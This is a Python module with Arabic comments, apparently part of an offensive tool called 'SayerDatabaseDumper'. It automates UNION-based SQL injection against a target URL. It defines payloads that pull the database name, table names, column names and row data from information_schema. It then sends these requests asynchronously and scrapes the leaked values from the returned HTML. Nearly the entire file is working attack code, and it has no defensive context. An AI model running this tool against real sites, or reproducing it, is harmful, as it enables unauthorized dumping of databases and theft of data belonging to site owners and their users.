import aiohttp
import re
from utils.display import print_status

class SayerDatabaseDumper:
    def __init__(self):
        # أنماط لاستخراج البيانات الحساسة
        self.dump_payloads = {
            "get_db": "UNION SELECT 1,database(),3,4,5--",
            "get_tables": "UNION SELECT 1,group_concat(table_name),3,4,5 FROM information_schema.tables WHERE table_schema=database()--",
            "get_columns": "UNION SELECT 1,group_concat(column_name),3,4,5 FROM information_schema.columns WHERE table_name='{table}'--",
            "dump_data": "UNION SELECT 1,group_concat({cols}),3,4,5 FROM {table}--"
        }

    async def dump_target(self, session, base_url, original_poc):
        """بدء عملية السحب التلقائي للبيانات"""
        print_status(f"Starting Automated Database Dump on: {base_url}", "warn")
        leaked_data = {}

        try:
            # 1. استخراج اسم قاعدة البيانات
            db_payload = original_poc.replace("UNION SELECT 1,2,3--", self.dump_payloads["get_db"])
            async with session.get(base_url + db_payload) as resp:
                text = await resp.text()
                db_name = self._extract_result(text)
                leaked_data['database'] = db_name or "Unknown"

            # 2. استخراج أسماء الجداول
            table_payload = original_poc.replace("UNION SELECT 1,2,3--", self.dump_payloads["get_tables"])
            async with session.get(base_url + table_payload) as resp:
                text = await resp.text()
                tables = self._extract_result(text)
                leaked_data['tables'] = tables.split(',') if tables else []

            print_status(f"Successfully dumped {len(leaked_data.get('tables', []))} tables.", "success")
            return leaked_data

        except Exception as e:
            return {"error": str(e)}

    def _extract_result(self, html):
        """دالة ذكية لاستخراج النص المحقون من وسط الـ HTML"""
        # تبحث عن النصوص التي تظهر عادة بين وسمين أو في أماكن غير معتادة
        match = re.search(r'([a-zA-Z0-9_]{3,100}(,[a-zA-Z0-9_]{3,100})*)', html)
        return match.group(1) if match else None